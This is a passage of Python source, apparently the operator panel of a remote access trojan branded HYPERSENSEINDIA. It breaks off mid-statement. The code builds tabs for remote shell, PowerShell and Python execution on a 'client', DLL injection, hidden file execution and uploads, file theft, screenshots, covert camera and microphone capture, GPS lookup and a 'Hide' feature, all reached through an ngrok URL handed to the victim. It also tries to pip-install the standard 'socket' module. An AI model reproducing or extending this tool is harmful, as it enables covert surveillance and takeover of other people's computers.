import sys
import subprocess
import os
import shutil
import tempfile
import wave
import io

def install_package(package):
    try:
        subprocess.check_call([sys.executable, "-m", "pip", "install", package, "--quiet"])
        return True
    except:
        return False

def check_and_install_dependencies():
    required = [
        ('requests', 'requests'),
        ('PIL', 'pillow'),
        ('cv2', 'opencv-python'),
        ('sounddevice', 'sounddevice'),
        ('soundfile', 'soundfile'),
        ('psutil', 'psutil'),
        ('numpy', 'numpy'),
        ('geocoder', 'geocoder'),
        ('socket', 'socket')
    ]
    
    for module_name, package_name in required:
        try:
            __import__(module_name)
            print(f"✅ {module_name} already installed")
        except ImportError:
            print(f"📦 Installing {package_name}...")
            if install_package(package_name):
                print(f"✅ {package_name} installed successfully")
            else:
                print(f"❌ Failed to install {package_name}")

check_and_install_dependencies()

import tkinter as tk
from tkinter import scrolledtext, messagebox, ttk, filedialog
import requests
import threading
import json
from datetime import datetime
import os
import time
import subprocess
import base64
import sys
import http.server
import socketserver
import urllib.parse
import shutil
import psutil
import io
from PIL import Image, ImageTk
import sounddevice as sd
import soundfile as sf
import cv2
import numpy as np
import socket
import geocoder
import wave
import tempfile

APP_NAME = "HYPERSENSEINDIA"
BRAND = "AG HYDRAX FF"
VERSION = "3.0"
DEV = "AG HYDRAX FF TEAM"

def get_admin_xshare():
    docs = os.path.join(os.path.expanduser("~"), "Documents")
    xshare = os.path.join(docs, "XSHARE")
    os.makedirs(xshare, exist_ok=True)
    return xshare

XSHARE_FOLDER = get_admin_xshare()

def format_size(size):
    for unit in ['B', 'KB', 'MB', 'GB']:
        if size < 1024:
            return f"{size:.1f} {unit}"
        size /= 1024
    return f"{size:.1f} TB"

def save_audio_wav(audio_bytes, prefix="voice"):
    timestamp = int(time.time())
    file_path = os.path.join(XSHARE_FOLDER, f"{prefix}_{timestamp}.wav")
    try:
        if len(audio_bytes) > 44 and audio_bytes[:4] == b'RIFF':
            with open(file_path, 'wb') as f:
                f.write(audio_bytes)
        else:
            with wave.open(file_path, 'wb') as wf:
                wf.setnchannels(1)
                wf.setsampwidth(2)
                wf.setframerate(44100)
                wf.writeframes(audio_bytes)
    except:
        with open(file_path, 'wb') as f:
            f.write(audio_bytes)
    return file_path

class AdminPanel:
    def __init__(self, root):
        self.root = root
        self.root.title(f"🔐 {APP_NAME} - {BRAND} v{VERSION}")
        self.root.geometry("1400x900")
        self.root.configure(bg='#0a0a0a')
        
        # Brand Header
        header = tk.Frame(root, bg='#0a0a0a', relief=tk.RAISED, bd=2)
        header.pack(pady=5, fill=tk.X, padx=10)
        
        tk.Label(header, text=f"{APP_NAME}", font=('Arial', 18, 'bold'), 
                fg='#00ff00', bg='#0a0a0a').pack(side=tk.LEFT, padx=20)
        tk.Label(header, text=f"{BRAND}", font=('Arial', 12, 'bold'), 
                fg='#ff8800', bg='#0a0a0a').pack(side=tk.LEFT, padx=10)
        tk.Label(header, text=f"v{VERSION} | {DEV}", font=('Arial', 9), 
                fg='#888', bg='#0a0a0a').pack(side=tk.RIGHT, padx=20)
        
        tk.Label(header, text="🎵 WAV Format", font=('Arial', 8), 
                fg='#4CAF50', bg='#0a0a0a').pack(side=tk.RIGHT, padx=10)
        
        # XSHARE Info
        info_frame = tk.Frame(root, bg='#1a1a2e', relief=tk.RAISED, bd=2)
        info_frame.pack(pady=2, fill=tk.X, padx=10)
        
        tk.Label(info_frame, text=f"📁 XSHARE Folder: {XSHARE_FOLDER}", 
                font=('Arial', 8), fg='#4CAF50', bg='#1a1a2e').pack(side=tk.LEFT, padx=10)
        
        # Client Selection
        client_frame = tk.Frame(root, bg='#1a1a2e', relief=tk.RAISED, bd=2)
        client_frame.pack(pady=2, fill=tk.X, padx=10)
        
        tk.Label(client_frame, text="👥 Active Clients:", font=('Arial', 9, 'bold'), 
                fg='#4CAF50', bg='#1a1a2e').pack(side=tk.LEFT, padx=10)
        
        self.client_combo = ttk.Combobox(client_frame, values=["No Clients"], state='readonly', width=30)
        self.client_combo.pack(side=tk.LEFT, padx=5)
        self.client_combo.set("No Clients")
        self.client_combo.bind('<<ComboboxSelected>>', self.on_client_select)
        
        self.client_info_label = tk.Label(client_frame, text="", font=('Arial', 8), 
                                         fg='#888', bg='#1a1a2e')
        self.client_info_label.pack(side=tk.LEFT, padx=10)
        
        self.refresh_clients_btn = tk.Button(client_frame, text="🔄 Refresh Clients", 
                                            command=self.refresh_clients,
                                            bg='#2196F3', fg='black', padx=10,
                                            font=('Arial', 8, 'bold'))
        self.refresh_clients_btn.pack(side=tk.RIGHT, padx=5)
        
        self.current_client = None
        self.client_urls = {}
        
        # Server controls
        server_frame = tk.Frame(root, bg='#1a1a2e', relief=tk.RAISED, bd=2)
        server_frame.pack(pady=5, fill=tk.X, padx=10)
        
        tk.Label(server_frame, text="🚀 HTTP SERVER (ngrok)", font=('Arial', 11, 'bold'), 
                fg='#4CAF50', bg='#1a1a2e').pack(side=tk.LEFT, padx=10)
        
        controls = tk.Frame(server_frame, bg='#1a1a2e')
        controls.pack(side=tk.LEFT, padx=20)
        
        tk.Label(controls, text="Port:", fg='white', bg='#1a1a2e').pack(side=tk.LEFT, padx=5)
        self.port_entry = tk.Entry(controls, width=6)
        self.port_entry.insert(0, "4444")
        self.port_entry.pack(side=tk.LEFT, padx=5)
        
        self.start_btn = tk.Button(controls, text="▶ Start", command=self.start_server,
                                  bg='#4CAF50', fg='black', padx=10)
        self.start_btn.pack(side=tk.LEFT, padx=5)
        
        self.stop_btn = tk.Button(controls, text="⏹ Stop", command=self.stop_server,
                                 bg='#f44336', fg='white', padx=10)
        self.stop_btn.pack(side=tk.LEFT, padx=5)
        self.stop_btn.config(state=tk.DISABLED)
        
        # URL Display
        url_frame = tk.Frame(root, bg='#1a1a2e', relief=tk.RAISED, bd=2)
        url_frame.pack(pady=5, fill=tk.X, padx=10)
        
        tk.Label(url_frame, text="🔗 GIVE THIS URL TO CLIENT:", font=('Arial', 9, 'bold'), 
                fg='#FF9800', bg='#1a1a2e').pack(side=tk.LEFT, padx=10)
        
        self.url_display = tk.Entry(url_frame, width=50, font=('Arial', 9), fg='#4CAF50', bg='#0a0a0a')
        self.url_display.pack(side=tk.LEFT, padx=10, fill=tk.X, expand=True)
        self.url_display.insert(0, "Start server to get URL")
        
        self.copy_btn = tk.Button(url_frame, text="📋 Copy", command=self.copy_url,
                                 bg='#2196F3', fg='white', padx=10)
        self.copy_btn.pack(side=tk.LEFT, padx=5)
        
        self.status_label = tk.Label(root, text="🔴 Offline", font=('Arial', 10, 'bold'), 
                                     fg='red', bg='#0a0a0a')
        self.status_label.pack(pady=2)
        
        self.client_status = tk.Label(root, text="🔴 No Client", font=('Arial', 9, 'bold'), 
                                     fg='red', bg='#0a0a0a')
        self.client_status.pack(pady=2)
        
        # Main Notebook
        self.notebook = ttk.Notebook(root)
        self.notebook.pack(pady=5, fill=tk.BOTH, expand=True, padx=10)
        
        self.setup_console_tab()
        self.setup_powershell_tab()
        self.setup_python_tab()
        self.setup_dll_tab()
        self.setup_run_tab()
        self.setup_file_transfer_tab()
        self.setup_process_tab()
        self.setup_screenshot_tab()
        self.setup_camera_tab()
        self.setup_voice_tab()
        self.setup_chat_tab()
        self.setup_logs_tab()
        self.setup_xshare_tab()
        self.setup_gps_tab()
        self.setup_apps_tab()
        self.setup_search_exe_tab()
        self.setup_hide_tab()
        
        self.server_running = False
        self.base_url = ""
        self.httpd = None
        self.ngrok_process = None
        self.client_connected = False
        self.client_name = ""
        self.files_dir = XSHARE_FOLDER
        self.process_data = []
        self.clients = {}
        self.chat_messages = []
        self.client_logs = []
        self.screenshot_image = None
        self.recording = False
        self.audio_data = []
        self.sample_rate = 44100
        self.voice_file_path = None
        self.client_console_output = ""
        self.browse_files = []
        self.all_apps = []
        self.screenshot_preview_image = None
        self.voice_recording_active = False
        
    def on_client_select(self, event):
        selected = self.client_combo.get()
        if selected and selected != "No Clients":
            self.current_client = selected
            self.log(f"🔄 Switched to client: {selected}")
            self.client_info_label.config(text=f"✅ Controlling: {selected}")
            self.refresh_client_files()
            self.refresh_processes()
    
    def setup_console_tab(self):
        tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(tab, text="💻 Console")
        
        top_frame = tk.Frame(tab, bg='#0a0a0a')
        top_frame.pack(pady=5, fill=tk.X, padx=10)
        
        tk.Label(top_frame, text="CMD>", font=('Consolas', 10), 
                fg='#00ff00', bg='#0a0a0a').pack(side=tk.LEFT, padx=5)
        
        self.cmd_entry = tk.Entry(top_frame, width=70, font=('Consolas', 10), bg='#1a1a1a', fg='#00ff00')
        self.cmd_entry.pack(side=tk.LEFT, padx=5, fill=tk.X, expand=True)
        self.cmd_entry.bind('<Return>', lambda e: self.send_command())
        
        self.send_btn = tk.Button(top_frame, text="▶ Run", command=self.send_command,
                                 bg='#2196F3', fg='black', padx=10)
        self.send_btn.pack(side=tk.LEFT, padx=5)
        
        self.refresh_console_btn = tk.Button(top_frame, text="🔄 Refresh", command=self.refresh_console,
                                           bg='#4CAF50', fg='black', padx=10)
        self.refresh_console_btn.pack(side=tk.LEFT, padx=5)
        
        self.clear_btn = tk.Button(top_frame, text="🗑 Clear", command=self.clear_console,
                                  bg='#FF9800', fg='black', padx=10)
        self.clear_btn.pack(side=tk.LEFT, padx=5)
        
        # NO LIMIT - Unlimited scrollback
        self.output_area = scrolledtext.ScrolledText(tab, wrap=tk.WORD, 
                                                     width=90, height=35,
                                                     bg='#0a0a0a', fg='#00ff00', 
                                                     font=('Consolas', 9))
        self.output_area.pack(pady=5, fill=tk.BOTH, expand=True, padx=10)
    
    def setup_powershell_tab(self):
        tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(tab, text="⚡ PowerShell")
        
        top_frame = tk.Frame(tab, bg='#0a0a0a')
        top_frame.pack(pady=5, fill=tk.X, padx=10)
        
        tk.Label(top_frame, text="PS>", font=('Consolas', 10), 
                fg='#00ff00', bg='#0a0a0a').pack(side=tk.LEFT, padx=5)
        
        self.ps_entry = tk.Entry(top_frame, width=70, font=('Consolas', 10), bg='#1a1a1a', fg='#00ff00')
        self.ps_entry.pack(side=tk.LEFT, padx=5, fill=tk.X, expand=True)
        self.ps_entry.bind('<Return>', lambda e: self.send_powershell())
        
        self.ps_btn = tk.Button(top_frame, text="▶ Run", command=self.send_powershell,
                               bg='#2196F3', fg='black', padx=10)
        self.ps_btn.pack(side=tk.LEFT, padx=5)
        
        self.refresh_ps_btn = tk.Button(top_frame, text="🔄 Refresh", command=self.refresh_ps,
                                      bg='#4CAF50', fg='black', padx=10)
        self.refresh_ps_btn.pack(side=tk.LEFT, padx=5)
        
        self.ps_clear = tk.Button(top_frame, text="🗑 Clear", command=self.clear_ps,
                                 bg='#FF9800', fg='black', padx=10)
        self.ps_clear.pack(side=tk.LEFT, padx=5)
        
        self.ps_output = scrolledtext.ScrolledText(tab, wrap=tk.WORD, 
                                                   width=90, height=35,
                                                   bg='#0a0a0a', fg='#00ff00', 
                                                   font=('Consolas', 9))
        self.ps_output.pack(pady=5, fill=tk.BOTH, expand=True, padx=10)
    
    def setup_python_tab(self):
        tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(tab, text="🐍 Python")
        
        top_frame = tk.Frame(tab, bg='#0a0a0a')
        top_frame.pack(pady=5, fill=tk.X, padx=10)
        
        tk.Label(top_frame, text=">>>", font=('Consolas', 10), 
                fg='#00ff00', bg='#0a0a0a').pack(side=tk.LEFT, padx=5)
        
        self.py_entry = tk.Entry(top_frame, width=70, font=('Consolas', 10), bg='#1a1a1a', fg='#00ff00')
        self.py_entry.pack(side=tk.LEFT, padx=5, fill=tk.X, expand=True)
        self.py_entry.bind('<Return>', lambda e: self.send_python())
        
        self.py_btn = tk.Button(top_frame, text="▶ Run", command=self.send_python,
                               bg='#2196F3', fg='black', padx=10)
        self.py_btn.pack(side=tk.LEFT, padx=5)
        
        self.refresh_py_btn = tk.Button(top_frame, text="🔄 Refresh", command=self.refresh_py,
                                      bg='#4CAF50', fg='black', padx=10)
        self.refresh_py_btn.pack(side=tk.LEFT, padx=5)
        
        self.py_clear = tk.Button(top_frame, text="🗑 Clear", command=self.clear_py,
                                 bg='#FF9800', fg='black', padx=10)
        self.py_clear.pack(side=tk.LEFT, padx=5)
        
        self.py_output = scrolledtext.ScrolledText(tab, wrap=tk.WORD, 
                                                   width=90, height=35,
                                                   bg='#0a0a0a', fg='#00ff00', 
                                                   font=('Consolas', 9))
        self.py_output.pack(pady=5, fill=tk.BOTH, expand=True, padx=10)
    
    def setup_dll_tab(self):
        tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(tab, text="💉 DLL Inject")
        
        frame = tk.Frame(tab, bg='#0a0a0a')
        frame.pack(pady=15, padx=20, fill=tk.X)
        
        tk.Label(frame, text="DLL File:", font=('Arial', 10, 'bold'), 
                fg='white', bg='#0a0a0a').grid(row=0, column=0, padx=5, pady=5, sticky='w')
        
        self.dll_entry = tk.Entry(frame, width=50, bg='#1a1a1a', fg='#00ff00')
        self.dll_entry.grid(row=0, column=1, padx=5, pady=5)
        
        self.browse_dll_btn = tk.Button(frame, text="📂 Browse", command=self.browse_dll,
                                       bg='#FF9800', fg='black', padx=10)
        self.browse_dll_btn.grid(row=0, column=2, padx=5, pady=5)
        
        tk.Label(frame, text="Target (PID or .exe):", font=('Arial', 10, 'bold'), 
                fg='white', bg='#0a0a0a').grid(row=1, column=0, padx=5, pady=5, sticky='w')
        
        target_frame = tk.Frame(frame, bg='#0a0a0a')
        target_frame.grid(row=1, column=1, padx=5, pady=5, sticky='w')
        
        self.target_entry = tk.Entry(target_frame, width=25, bg='#1a1a1a', fg='#00ff00')
        self.target_entry.pack(side=tk.LEFT, padx=2)
        self.target_entry.insert(0, "notepad.exe")
        
        self.find_pid_btn = tk.Button(target_frame, text="🔍 Find PID", command=self.find_pid_from_target,
                                     bg='#2196F3', fg='black', padx=8, font=('Arial', 8, 'bold'))
        self.find_pid_btn.pack(side=tk.LEFT, padx=2)
        
        self.pid_display = tk.Entry(frame, width=10, bg='#1a1a1a', fg='#FF9800')
        self.pid_display.grid(row=1, column=2, padx=5, pady=5, sticky='w')
        self.pid_display.insert(0, "PID")
        
        self.inject_btn = tk.Button(frame, text="💉 INJECT", command=self.inject_dll,
                                   bg='#f44336', fg='white', padx=20, pady=8,
                                   font=('Arial', 10, 'bold'))
        self.inject_btn.grid(row=2, column=0, columnspan=3, pady=15)
        
        self.dll_output = scrolledtext.ScrolledText(tab, wrap=tk.WORD, 
                                                    width=90, height=10,
                                                    bg='#0a0a0a', fg='#00ff00', 
                                                    font=('Consolas', 9))
        self.dll_output.pack(pady=5, fill=tk.BOTH, expand=True, padx=10)
    
    def setup_run_tab(self):
        tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(tab, text="🚀 Run File")
        
        frame = tk.Frame(tab, bg='#0a0a0a')
        frame.pack(pady=15, padx=20, fill=tk.X)
        
        tk.Label(frame, text="File (.exe/.py):", font=('Arial', 10, 'bold'), 
                fg='white', bg='#0a0a0a').grid(row=0, column=0, padx=5, pady=5, sticky='w')
        
        self.run_file_entry = tk.Entry(frame, width=50, bg='#1a1a1a', fg='#00ff00')
        self.run_file_entry.grid(row=0, column=1, padx=5, pady=5)
        
        self.browse_run_btn = tk.Button(frame, text="📂 Browse", command=self.browse_run_file,
                                       bg='#FF9800', fg='black', padx=10)
        self.browse_run_btn.grid(row=0, column=2, padx=5, pady=5)
        
        tk.Label(frame, text="Arguments:", font=('Arial', 10, 'bold'), 
                fg='white', bg='#0a0a0a').grid(row=1, column=0, padx=5, pady=5, sticky='w')
        
        self.run_args_entry = tk.Entry(frame, width=50, bg='#1a1a1a', fg='#00ff00')
        self.run_args_entry.grid(row=1, column=1, padx=5, pady=5)
        self.run_args_entry.insert(0, "")
        
        opt_frame = tk.Frame(tab, bg='#0a0a0a')
        opt_frame.pack(pady=10, padx=20, fill=tk.X)
        
        self.run_hidden_var = tk.IntVar(value=1)
        tk.Checkbutton(opt_frame, text="Save to H+S (Hidden)", variable=self.run_hidden_var,
                      fg='white', bg='#0a0a0a', selectcolor='#0a0a0a').pack(side=tk.LEFT, padx=10)
        
        self.run_btn = tk.Button(tab, text="🚀 RUN ON CLIENT", command=self.run_file_on_client,
                                bg='#4CAF50', fg='black', padx=20, pady=8,
                                font=('Arial', 10, 'bold'))
        self.run_btn.pack(pady=15)
        
        self.run_output = scrolledtext.ScrolledText(tab, wrap=tk.WORD, 
                                                    width=90, height=10,
                                                    bg='#0a0a0a', fg='#00ff00', 
                                                    font=('Consolas', 9))
        self.run_output.pack(pady=5, fill=tk.BOTH, expand=True, padx=10)
    
    def setup_file_transfer_tab(self):
        tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(tab, text="📁 File Transfer")
        
        upload_frame = tk.LabelFrame(tab, text="⬆ Upload to Client", font=('Arial', 10, 'bold'),
                                    fg='#4CAF50', bg='#0a0a0a')
        upload_frame.pack(pady=5, fill=tk.X, padx=10)
        
        upload_row = tk.Frame(upload_frame, bg='#0a0a0a')
        upload_row.pack(pady=5, padx=10, fill=tk.X)
        
        tk.Label(upload_row, text="File:", fg='white', bg='#0a0a0a').pack(side=tk.LEFT, padx=5)
        self.upload_entry = tk.Entry(upload_row, width=50, bg='#1a1a1a', fg='#00ff00')
        self.upload_entry.pack(side=tk.LEFT, padx=5, fill=tk.X, expand=True)
        
        self.upload_browse = tk.Button(upload_row, text="Browse", command=self.browse_upload,
                                      bg='#FF9800', fg='black', padx=10)
        self.upload_browse.pack(side=tk.LEFT, padx=5)
        
        upload_opts = tk.Frame(upload_frame, bg='#0a0a0a')
        upload_opts.pack(pady=5, padx=10, fill=tk.X)
        
        self.upload_hidden = tk.IntVar(value=1)
        tk.Checkbutton(upload_opts, text="H+S (Hidden + System)", variable=self.upload_hidden,
                      fg='white', bg='#0a0a0a', selectcolor='#0a0a0a').pack(side=tk.LEFT, padx=10)
        
        self.upload_btn = tk.Button(upload_frame, text="⬆ Upload to Client", command=self.upload_file,
                                   bg='#4CAF50', fg='black', padx=20, pady=5, font=('Arial', 10, 'bold'))
        self.upload_btn.pack(pady=5)
        
        self.upload_speed = tk.Label(upload_frame, text="Speed: 0 KB/s", 
                                    fg='#00ff00', bg='#0a0a0a')
        self.upload_speed.pack(pady=2)
        
        download_frame = tk.LabelFrame(tab, text="⬇ Download from Client (Browse)", font=('Arial', 10, 'bold'),
                                      fg='#FF9800', bg='#0a0a0a')
        download_frame.pack(pady=5, fill=tk.BOTH, expand=True, padx=10)
        
        download_row = tk.Frame(download_frame, bg='#0a0a0a')
        download_row.pack(pady=5, padx=10, fill=tk.X)
        
        tk.Label(download_row, text="Client Path:", fg='white', bg='#0a0a0a').pack(side=tk.LEFT, padx=5)
        
        self.download_path_entry = tk.Entry(download_row, width=40, bg='#1a1a1a', fg='#00ff00')
        self.download_path_entry.pack(side=tk.LEFT, padx=5, fill=tk.X, expand=True)
        self.download_path_entry.insert(0, "C:\\")
        
        self.browse_client_btn = tk.Button(download_row, text="📂 Browse", command=self.browse_client_files,
                                          bg='#2196F3', fg='black', padx=10)
        self.browse_client_btn.pack(side=tk.LEFT, padx=5)
        
        self.refresh_browse_btn = tk.Button(download_row, text="🔄 Refresh", command=self.refresh_browse_list,
                                          bg='#4CAF50', fg='black', padx=10)
        self.refresh_browse_btn.pack(side=tk.LEFT, padx=5)
        
        list_frame = tk.Frame(download_frame, bg='#0a0a0a')
        list_frame.pack(pady=5, padx=10, fill=tk.BOTH, expand=True)
        
        scrollbar = tk.Scrollbar(list_frame)
        scrollbar.pack(side=tk.RIGHT, fill=tk.Y)
        
        self.client_file_list = tk.Listbox(list_frame, bg='#1a1a1a', fg='#00ff00', 
                                           font=('Consolas', 9), yscrollcommand=scrollbar.set)
        self.client_file_list.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)
        scrollbar.config(command=self.client_file_list.yview)
        self.client_file_list.bind('<Double-Button-1>', self.on_client_file_select)
        
        download_btn_frame = tk.Frame(download_frame, bg='#0a0a0a')
        download_btn_frame.pack(pady=5, padx=10, fill=tk.X)
        
        self.download_btn = tk.Button(download_btn_frame, text="⬇ Download Selected", command=self.download_file,
                                     bg='#2196F3', fg='black', padx=20, pady=5, font=('Arial', 10, 'bold'))
        self.download_btn.pack(side=tk.LEFT, padx=5)
        
        self.download_speed = tk.Label(download_btn_frame, text="Speed: 0 KB/s", 
                                      fg='#00ff00', bg='#0a0a0a')
        self.download_speed.pack(side=tk.RIGHT, padx=10)
        
        self.transfer_output = scrolledtext.ScrolledText(tab, wrap=tk.WORD, 
                                                         width=90, height=6,
                                                         bg='#0a0a0a', fg='#00ff00', 
                                                         font=('Consolas', 9))
        self.transfer_output.pack(pady=5, fill=tk.BOTH, expand=True, padx=10)
    
    def setup_process_tab(self):
        tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(tab, text="📊 Processes")
        
        btn_frame = tk.Frame(tab, bg='#0a0a0a')
        btn_frame.pack(pady=5, fill=tk.X, padx=10)
        
        self.refresh_btn = tk.Button(btn_frame, text="🔄 Refresh", command=self.refresh_processes,
                                    bg='#2196F3', fg='black', padx=15, font=('Arial', 9, 'bold'))
        self.refresh_btn.pack(side=tk.LEFT, padx=5)
        
        self.kill_btn = tk.Button(btn_frame, text="🗡 Kill Selected", command=self.kill_process,
                                 bg='#f44336', fg='white', padx=15, font=('Arial', 9, 'bold'))
        self.kill_btn.pack(side=tk.LEFT, padx=5)
        
        self.search_label = tk.Label(btn_frame, text="Search:", fg='white', bg='#0a0a0a')
        self.search_label.pack(side=tk.LEFT, padx=5)
        
        self.search_entry = tk.Entry(btn_frame, width=15, bg='#1a1a1a', fg='#00ff00')
        self.search_entry.pack(side=tk.LEFT, padx=5)
        self.search_entry.bind('<KeyRelease>', lambda e: self.search_processes())
        
        self.search_clear = tk.Button(btn_frame, text="✕", command=self.clear_search,
                                     bg='#f44336', fg='white', padx=5, font=('Arial', 8, 'bold'))
        self.search_clear.pack(side=tk.LEFT, padx=2)
        
        columns = ('PID', 'Name', 'CPU%', 'Memory')
        self.process_tree = ttk.Treeview(tab, columns=columns, show='headings', height=25)
        self.process_tree.heading('PID', text='PID')
        self.process_tree.heading('Name', text='Process Name')
        self.process_tree.heading('CPU%', text='CPU %')
        self.process_tree.heading('Memory', text='Memory (MB)')
        self.process_tree.column('PID', width=80)
        self.process_tree.column('Name', width=350)
        self.process_tree.column('CPU%', width=80)
        self.process_tree.column('Memory', width=100)
        
        scrollbar = ttk.Scrollbar(tab, orient=tk.VERTICAL, command=self.process_tree.yview)
        self.process_tree.configure(yscrollcommand=scrollbar.set)
        self.process_tree.pack(pady=5, fill=tk.BOTH, expand=True, padx=10)
        scrollbar.pack(side=tk.RIGHT, fill=tk.Y, pady=5)
        
        self.process_tree.bind('<Double-Button-1>', self.on_process_double_click)
    
    def setup_screenshot_tab(self):
        tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(tab, text="📸 Screenshot")
        
        btn_frame = tk.Frame(tab, bg='#0a0a0a')
        btn_frame.pack(pady=20, padx=20, fill=tk.X)
        
        self.screenshot_btn = tk.Button(btn_frame, text="📸 Capture Client Screen", command=self.capture_screenshot,
                                       bg='#4CAF50', fg='black', padx=30, pady=15,
                                       font=('Arial', 12, 'bold'))
        self.screenshot_btn.pack(pady=10)
        
        self.refresh_screenshot_btn = tk.Button(btn_frame, text="🔄 Refresh", command=self.refresh_screenshot,
                                              bg='#2196F3', fg='black', padx=15, pady=5,
                                              font=('Arial', 9, 'bold'))
        self.refresh_screenshot_btn.pack(pady=5)
        
        self.screenshot_preview = tk.Label(tab, text="Screenshot will appear here", 
                                           fg='#888', bg='#0a0a0a', width=80, height=20)
        self.screenshot_preview.pack(pady=10, padx=20, fill=tk.BOTH, expand=True)
        
        btn_frame2 = tk.Frame(tab, bg='#0a0a0a')
        btn_frame2.pack(pady=5, fill=tk.X, padx=20)
        
        self.open_screenshot_btn = tk.Button(btn_frame2, text="📂 Open Screenshot Folder", 
                                            command=self.open_xshare_folder,
                                            bg='#2196F3', fg='black', padx=15, pady=5,
                                            font=('Arial', 9, 'bold'))
        self.open_screenshot_btn.pack(side=tk.LEFT, padx=5)
        
        self.screenshot_output = scrolledtext.ScrolledText(tab, wrap=tk.WORD, 
                                                           width=90, height=5,
                                                           bg='#0a0a0a', fg='#00ff00', 
                                                           font=('Consolas', 9))
        self.screenshot_output.pack(pady=5, fill=tk.X, padx=10)
    
    def setup_camera_tab(self):
        tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(tab, text="📷 Camera")
        
        btn_frame = tk.Frame(tab, bg='#0a0a0a')
        btn_frame.pack(pady=20, padx=20, fill=tk.X)
        
        self.cam_on_btn = tk.Button(btn_frame, text="📷 Camera ON", command=self.camera_on,
                                   bg='#4CAF50', fg='black', padx=20, pady=10,
                                   font=('Arial', 10, 'bold'))
        self.cam_on_btn.pack(side=tk.LEFT, padx=10)
        
        self.cam_off_btn = tk.Button(btn_frame, text="⏹ Camera OFF", command=self.camera_off,
                                    bg='#f44336', fg='white', padx=20, pady=10,
                                    font=('Arial', 10, 'bold'))
        self.cam_off_btn.pack(side=tk.LEFT, padx=10)
        
        self.cam_snap_btn = tk.Button(btn_frame, text="📸 Snapshot", command=self.camera_snapshot,
                                     bg='#FF9800', fg='black', padx=20, pady=10,
                                     font=('Arial', 10, 'bold'))
        self.cam_snap_btn.pack(side=tk.LEFT, padx=10)
        
        self.camera_output = scrolledtext.ScrolledText(tab, wrap=tk.WORD, 
                                                       width=90, height=10,
                                                       bg='#0a0a0a', fg='#00ff00', 
                                                       font=('Consolas', 9))
        self.camera_output.pack(pady=5, fill=tk.BOTH, expand=True, padx=10)
    
    def setup_voice_tab(self):
        tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(tab, text="🎤 Voice")
        
        tk.Label(tab, text="🎵 WAV Format (Works on all systems)", font=('Arial', 9, 'bold'), 
                fg='#4CAF50', bg='#0a0a0a').pack(pady=2)
        
        admin_voice_frame = tk.LabelFrame(tab, text="🎙️ Admin Voice (Speak to Client)", 
                                         font=('Arial', 10, 'bold'),
                                         fg='#4CAF50', bg='#0a0a0a')
        admin_voice_frame.pack(pady=5, fill=tk.X, padx=10)
        
        voice_btn_frame = tk.Frame(admin_voice_frame, bg='#0a0a0a')
        voice_btn_frame.pack(pady=5, padx=10, fill=tk.X)
        
        self.admin_record_btn = tk.Button(voice_btn_frame, text="🔴 Record & Send", 
                                         command=self.admin_start_voice,
                                         bg='#f44336', fg='white', padx=15, pady=5,
                                         font=('Arial', 9, 'bold'))
        self.admin_record_btn.pack(side=tk.LEFT, padx=5)
        
        self.admin_stop_btn = tk.Button(voice_btn_frame, text="⏹ Stop & Send", 
                                       command=self.admin_stop_voice,
                                       bg='#FF9800', fg='black', padx=15, pady=5,
                                       font=('Arial', 9, 'bold'))
        self.admin_stop_btn.pack(side=tk.LEFT, padx=5)
        self.admin_stop_btn.config(state=tk.DISABLED)
        
        self.play_voice_btn = tk.Button(voice_btn_frame, text="▶ Play Received Voice", 
                                       command=self.play_voice,
                                       bg='#2196F3', fg='black', padx=15, pady=5,
                                       font=('Arial', 9, 'bold'))
        self.play_voice_btn.pack(side=tk.LEFT, padx=5)
        
        client_voice_frame = tk.LabelFrame(tab, text="🎤 Capture Client Audio", 
                                          font=('Arial', 10, 'bold'),
                                          fg='#FF9800', bg='#0a0a0a')
        client_voice_frame.pack(pady=5, fill=tk.X, padx=10)
        
        client_voice_btn = tk.Frame(client_voice_frame, bg='#0a0a0a')
        client_voice_btn.pack(pady=5, padx=10, fill=tk.X)
        
        self.client_record_btn = tk.Button(client_voice_btn, text="🔴 Capture Client Audio", 
                                          command=self.client_start_voice,
                                          bg='#f44336', fg='white', padx=15, pady=5,
                                          font=('Arial', 9, 'bold'))
        self.client_record_btn.pack(side=tk.LEFT, padx=5)
        
        self.client_stop_btn = tk.Button(client_voice_btn, text="⏹ Stop & Send", 
                                        command=self.client_stop_voice,
                                        bg='#FF9800', fg='black', padx=15, pady=5,
                                        font=('Arial', 9, 'bold'))
        self.client_stop_btn.pack(side=tk.LEFT, padx=5)
        self.client_stop_btn.config(state=tk.DISABLED)
        
        self.voice_output = scrolledtext.ScrolledText(tab, wrap=tk.WORD, 
                                                      width=90, height=10,
                                                      bg='#0a0a0a', fg='#00ff00', 
                                                      font=('Consolas', 9))
        self.voice_output.pack(pady=5, fill=tk.BOTH, expand=True, padx=10)
        
        self.audio_data = []
        self.recording = False
        self.voice_file_path = None
    
    def setup_chat_tab(self):
        tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(tab, text="💬 Chat")
        
        chat_display_frame = tk.Frame(tab, bg='#0a0a0a')
        chat_display_frame.pack(pady=5, fill=tk.BOTH, expand=True, padx=10)
        
        self.chat_display = scrolledtext.ScrolledText(chat_display_frame, wrap=tk.WORD,
                                                      width=90, height=15,
                                                      bg='#0a0a0a', fg='#00ff00', 
                                                      font=('Consolas', 9))
        self.chat_display.pack(fill=tk.BOTH, expand=True)
        self.chat_display.config(state=tk.DISABLED)
        
        chat_input_frame = tk.Frame(tab, bg='#0a0a0a')
        chat_input_frame.pack(pady=5, fill=tk.X, padx=10)
        
        self.chat_entry = tk.Entry(chat_input_frame, width=70, font=('Consolas', 10), bg='#1a1a1a', fg='#00ff00')
        self.chat_entry.pack(side=tk.LEFT, padx=5, fill=tk.X, expand=True)
        self.chat_entry.bind('<Return>', lambda e: self.send_chat_message())
        
        self.chat_send_btn = tk.Button(chat_input_frame, text="📤 Send", command=self.send_chat_message,
